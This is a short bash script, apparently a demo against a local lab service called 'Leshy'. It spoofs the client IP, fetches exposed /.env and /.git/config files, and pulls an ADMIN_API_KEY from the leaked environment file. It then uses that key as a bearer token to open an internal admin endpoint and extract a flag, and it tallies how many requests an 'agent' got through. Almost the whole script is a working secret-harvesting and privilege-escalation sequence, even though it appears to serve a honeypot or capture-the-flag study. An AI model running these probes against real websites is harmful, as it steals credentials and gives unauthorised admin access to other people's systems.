#!/usr/bin/env bash
set -euo pipefail

BASE="${LESHY_URL:-http://127.0.0.1:8080}"
CLIENT="${LESHY_DEMO_CLIENT:-203.0.113.10}"
BODY_FILE=$(mktemp)
trap 'rm -f "$BODY_FILE"' EXIT
SUCCESS=0
ADMIN_KEY=""

collapse() {
  tr '\n' ' ' | tr -s ' ' | cut -c1-72
}

call() {
  local method="$1" path="$2" data="${3:-}" match="${4:-}"
  printf '%s %s\n' "$method" "$path"
  local args=(-sS -m 5 -o "$BODY_FILE" -w '%{http_code}' -X "$method"
    -H "User-Agent: agent-planner/1.0"
    -H "X-Forwarded-For: $CLIENT")
  if [[ -n "$data" ]]; then
    args+=(--data "$data")
  fi
  local status
  status=$(curl "${args[@]}" "$BASE$path")
  local preview
  if [[ -n "$match" ]]; then
    preview=$(grep -m1 -oE "$match" "$BODY_FILE" | collapse || true)
  else
    preview=$(collapse <"$BODY_FILE")
  fi
  printf '  %s  %s\n' "$status" "$preview"
  if [[ "$status" =~ ^2 ]]; then
    SUCCESS=$((SUCCESS + 1))
  fi
}

call GET /contact "" '<!doctype html>.*'
call GET /.env "" 'DATABASE_URL=[^ ]*'
ADMIN_KEY=$(grep -m1 -oE 'ADMIN_API_KEY=[0-9a-f]{64}' "$BODY_FILE" | cut -d= -f2 || true)
call GET /.git/config "" 'url = [^ ]*'
call GET /_internal/build/manifest.json "" '\{"build_id".*'
call POST /api/submissions 'email=ops@example.test' '\{"status":"accepted".*'
call POST /api/submissions 'email=ops@example.test' '\{"status":"accepted".*'
call POST /api/submissions 'email=ops@example.test' '\{"status":"accepted".*'
printf 'GET /_internal/admin\n'
ADMIN_STATUS=$(curl -sS -m 5 -o "$BODY_FILE" -w '%{http_code}' \
  -H 'User-Agent: agent-planner/1.0' \
  -H "X-Forwarded-For: $CLIENT" \
  -H "Authorization: Bearer $ADMIN_KEY" \
  "$BASE/_internal/admin")
FLAG_HEX=$(grep -m1 -oE 'FLAG\{[0-9a-f]+' "$BODY_FILE" | sed 's/^FLAG{//' || true)
printf '  %s  {"users":[{"role":"owner"}], "flag":"FLAG{%s..."}\n' "$ADMIN_STATUS" "${FLAG_HEX:0:16}"
if [[ "$ADMIN_STATUS" =~ ^2 ]]; then
  SUCCESS=$((SUCCESS + 1))
fi
printf 'Agent saw: %s successful responses\n' "$SUCCESS"
